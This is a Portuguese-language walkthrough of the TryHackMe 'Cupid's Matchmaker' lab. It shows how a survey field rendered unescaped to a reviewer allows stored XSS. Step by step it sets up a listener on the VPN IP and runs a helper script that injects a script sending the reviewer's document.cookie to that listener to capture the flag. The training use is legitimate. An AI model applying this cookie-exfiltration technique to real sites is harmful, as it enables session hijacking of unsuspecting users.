# Cupid's Matchmaker

Na sala [Cupid's Matchmaker](https://tryhackme.com/room/lafb2026e3), uma equipe de revisão lê as respostas de um formulário de perfil. O campo de texto é mostrado ao revisor sem neutralizar HTML e JavaScript. Assim, um script salvo no formulário executa no navegador do revisor e pode enviar o cookie dele para um receptor controlado pelo participante.

Use a Kali local conectada à VPN do TryHackMe. Inicie a **Lab Machine** e anote seu IP. A aplicação responde na porta `5000`.

```bash
export TARGET='IP_DA_LAB_MACHINE'
curl -i "http://$TARGET:5000/"
```

## 1. Reconhecer o formulário

A página principal liga para `/survey`. Inspecione os campos do formulário. Os obrigatórios são `name`, `age`, `gender`, `seeking`, `ideal_date`, `describe_yourself` e `looking_for`; `dealbreakers` é opcional.

```bash
curl -s "http://$TARGET:5000/survey" |
  grep -E '<form|<input|<select|<textarea'
```

O texto da sala diz que pessoas reais revisam cada resposta. Isso indica que o conteúdo da pesquisa será exibido em outra sessão. O teste abaixo usa `ideal_date` para verificar se o navegador dessa sessão executa JavaScript inserido por um usuário.

## 2. Preparar o receptor na VPN

Identifique o IP da VPN por onde a Lab Machine consegue alcançar seu computador. Se a VPN estiver configurada diretamente na Kali, use o IP de `tun0`: crie uma pasta vazia e inicie um servidor HTTP restrito a esse endereço, em um segundo terminal:

```bash
ip route get "$TARGET"
export VPN_IP='IP_DA_INTERFACE_VPN'
mkdir -p /tmp/cupids-callback
python3 -m http.server 8000 --bind "$VPN_IP" --directory /tmp/cupids-callback
```

O servidor registra no terminal as requisições recebidas. A pasta vazia impede que ele sirva arquivos da sua pasta de trabalho.

Se a Kali usa a VPN do **Windows**, o IP de `tun0` pode não existir na Kali e o callback precisa chegar ao IP VPN do Windows. Nesse caso, abra um PowerShell no Windows, entre na pasta `series/love-at-first-breach-2026` do repositório e inicie o [receptor de callback](scripts/receive_callback.ps1):

```powershell
$env:VPN_IP = 'IP_DA_VPN_DO_WINDOWS'
.\scripts\receive_callback.ps1 -BindIP $env:VPN_IP -Port 8000
```

Na Kali, use o mesmo IP em `export VPN_IP='IP_DA_VPN_DO_WINDOWS'`. O receptor mostra a URL recebida e a versão decodificada no terminal; encerre-o com `Ctrl+C` após a leitura.

## 3. Enviar a pesquisa com o teste XSS

Em outro terminal da Kali, entre na pasta `series/love-at-first-breach-2026` e use o [script da pesquisa](scripts/cupids_matchmaker_survey.py), ou reproduza seu `POST /survey`. Passe a URL da VM e a URL do receptor na VPN:

```bash
cd series/love-at-first-breach-2026
python3 scripts/cupids_matchmaker_survey.py \
  "http://$TARGET:5000" "http://$VPN_IP:8000"
```

O script preenche os campos comuns e insere em `ideal_date` um elemento `<script>` que cria uma imagem apontando para `http://$VPN_IP:8000/?c=` mais o valor de `document.cookie`, codificado para URL. Aguarde a revisão automática. No terminal do receptor, uma linha `GET /?c=...` confirma que o JavaScript executou. Decodifique a parte depois de `c=` como URL; o cookie contém `flag=THM{...}`. Envie a flag ao campo da sala e encerre o receptor com `Ctrl+C`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | `THM{XSS...}` |

## Arquivos auxiliares

- [cupids_matchmaker_survey.py](scripts/cupids_matchmaker_survey.py) - Automatiza as requisições ao formulário de pesquisa.
- [receive_callback.ps1](scripts/receive_callback.ps1) - Recebe o callback pelo IP VPN do Windows quando a Kali depende da conexão do host.
